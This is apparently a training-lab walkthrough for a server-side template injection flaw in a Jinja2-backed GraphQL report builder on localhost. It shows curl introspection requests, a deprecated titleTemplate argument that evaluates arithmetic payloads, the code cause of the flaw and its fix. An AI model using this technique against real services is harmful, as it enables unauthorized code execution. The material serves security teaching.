# Walkthrough: Report builder title argument (GQL-01)

**Engine:** Jinja2 3.1.6 on Python 3.12 (worker `api-gql-title`) · **Account:** `leo.martins` ·
**API:** GraphQL, `http://127.0.0.1:8580/graphql`

## 1. Read the schema

Sign in as `leo.martins` and copy the key from **My account → API access**. The Developers page says the
report builder's GraphQL API documents itself, so ask it. A default introspection query (the one GraphiQL and
Postman send) lists each field's arguments:

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ __type(name: \"Query\") { fields { name args { name } } } }"}' \
  | jq -c '.data.__type.fields[] | select(.name == "reportPreview" or .name == "reports")'
```

```
{"name":"reports","args":[]}
{"name":"reportPreview","args":[{"name":"id"},{"name":"period"}]}
```

`reportPreview(id, period)` returns a saved report printed as a page.

## 2. Ask for deprecated arguments too

`__Field.args` leaves deprecated arguments out unless you pass `includeDeprecated: true`, and so does every
generated documentation page:

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ __type(name: \"Query\") { fields { name args(includeDeprecated: true) { name isDeprecated deprecationReason description } } } }"}' \
  | jq '.data.__type.fields[] | select(.name == "reportPreview") | .args[] | select(.isDeprecated)'
```

```json
{
  "name": "titleTemplate",
  "isDeprecated": true,
  "deprecationReason": "Report titles come from the saved report. Clients from 4.0 on do not send a title.",
  "description": "Title printed on the report instead of the report's name. Report fields can be used, for example\n{{ report.name }} for {{ report.period }}."
}
```

The argument is deprecated, not removed: the server still accepts it.

## 3. A normal preview

Report IDs are global IDs (`reports { id }`; `UmVwb3J0OjE=` is base64 for `Report:1`, *Aged receivables*):

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ reportPreview(id: \"UmVwb3J0OjE=\") { period rowCount html } }"}' \
  | jq -r .data.reportPreview.html | grep -E 'nf-report-title|nf-report-meta'
```

```html
  <h1 class="nf-report-title" style="...">Aged receivables</h1>
  <p class="nf-report-meta" style="...">December 2026 &middot; 58 rows &middot; Leo Martins &middot; generated 03 Dec 2026 11:09</p>
```

## 4. The title is evaluated

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ reportPreview(id: \"UmVwb3J0OjE=\", titleTemplate: \"Credit control for {{ report.period }}: {{ 7*7 }}\") { html } }"}' \
  | jq -r .data.reportPreview.html | grep -o '<h1 class="nf-report-title"[^>]*>[^<]*</h1>'
```

```html
<h1 class="nf-report-title" style="...">Credit control for December 2026: 49</h1>
```

`{{ report.period }}` was filled in and `{{ 7*7 }}` was calculated: the title is template source, not text.

## 5. Compute the designated value

Use the two numbers shown on the lab page (here 8735 and 6190):

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ reportPreview(id: \"UmVwb3J0OjE=\", titleTemplate: \"{{ 8735*6190 }}\") { html } }"}' \
  | jq -r .data.reportPreview.html | grep -o '<h1 class="nf-report-title"[^>]*>[^<]*</h1>'
```

```html
<h1 class="nf-report-title" style="...">54069650</h1>
```

The lab page reports *The server computed 8735 × 6190 = 54069650 in the api.gql.title response*. Typing the
product into the title does not count: the validator checks that the number is in none of the arguments.

## 6. Why it works

`resolve_report_preview()` passes `titleTemplate` to the report service as `title` with the report's display
fields and rows (`api.gql.title`). `vulnerable_render()` replaces the `{{ title }}` slot of the layout file
with the title and compiles the result with `Environment(autoescape=True).from_string()`. Autoescaping only
encodes what a template prints; the title is part of the template, so its expressions run.

## 7. The fix

Switch to the patched build and repeat step 5: the page shows `<h1 class="nf-report-title" ...>{{ 8735*6190 }}</h1>`.
`secure_render()` loads the layout as a fixed file and passes the title as data, printed by `{{ title }}` as
escaped text. Deprecating the argument changed nothing: an argument the server accepts has to be safe, or be
removed.
